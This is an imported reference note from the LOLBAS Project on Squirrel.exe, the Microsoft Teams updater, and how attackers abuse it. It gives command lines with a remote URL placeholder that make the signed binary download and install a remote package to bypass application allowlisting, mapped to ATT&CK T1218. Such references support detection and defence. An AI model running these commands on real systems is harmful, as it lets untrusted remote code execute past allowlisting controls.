---
title: "Squirrel.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, awl-bypass, download, execute]
---
# Squirrel.exe

Binary to update the existing installed Nuget/squirrel package. Part of Microsoft Teams installation.

## How attackers use it
- **Download** (T1218): The above binary will go to url and look for RELEASES file and download the nuget package.
  `squirrel.exe --download {REMOTEURL}`
- **AWL Bypass** (T1218): The above binary will go to url and look for RELEASES file, download and install the nuget package.
  `squirrel.exe --update {REMOTEURL}`
- **Execute** (T1218): The above binary will go to url and look for RELEASES file, download and install the nuget package.
  `squirrel.exe --update {REMOTEURL}`
- **AWL Bypass** (T1218): The above binary will go to url and look for RELEASES file, download and install the nuget package.
  `squirrel.exe --updateRollback={REMOTEURL}`
- **Execute** (T1218): The above binary will go to url and look for RELEASES file, download and install the nuget package.
  `squirrel.exe --updateRollback={REMOTEURL}`

## Normal locations
- `C:\Users\<username>\AppData\Local\Microsoft\Teams\current\Squirrel.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
